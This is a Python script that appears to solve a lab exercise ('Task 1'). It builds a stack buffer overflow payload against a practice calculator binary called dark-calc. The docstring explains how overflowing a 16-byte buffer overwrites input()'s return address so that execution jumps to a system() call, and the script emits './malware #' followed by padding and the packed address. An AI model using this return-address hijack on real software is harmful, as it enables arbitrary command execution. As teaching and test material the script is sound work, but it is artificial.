#!/usr/bin/env python3
"""Task 1: build the payload for attack/dark-calc.

Goal: make dark-calc execute ./malware, so that its output contains
      "You have successfully detonated the bomb! Congratulations!"

Idea
----
input() reads our line into a 16-byte buffer that lives at rbp-0x10, so the
write goes on over the saved rbp and over input()'s return address:

    rbp-0x10 .. rbp-0x01   char expression[16]
    rbp+0x00 .. rbp+0x07   saved rbp of main
    rbp+0x08 .. rbp+0x0f   return address into main (0x401ad1)

Before returning, input() also does strcpy(command_buf, expression), i.e. the
very same bytes are copied to the global command_buf at 0x6030d0.  So instead
of returning to main we return straight into eval()+0x94:

    0x401a6b:  mov $0x6030d0, %edi     ; command_buf
    0x401a70:  call system@plt

which is exactly system(command_buf) -- the "echo $((" / "))" wrapper of eval()
is skipped.  The leading part of the buffer therefore has to be a valid shell
command, and a '#' turns the padding and the return address behind it into a
shell comment.
"""
import struct
import sys

BUFFER_SIZE = 0x10        # char expression[MAXLEN + 1]
SAVED_RBP_SIZE = 0x8      # saved rbp of main
SYSTEM_CALL = 0x401A6B    # mov $0x6030d0, %edi ; call system@plt

command = b"./malware #"
assert len(command) <= BUFFER_SIZE + SAVED_RBP_SIZE
assert b"\n" not in command

payload = bytearray(command)
payload += b"\x90" * (BUFFER_SIZE + SAVED_RBP_SIZE - len(payload))
payload += struct.pack("<Q", SYSTEM_CALL)

sys.stdout.buffer.write(bytes(payload))
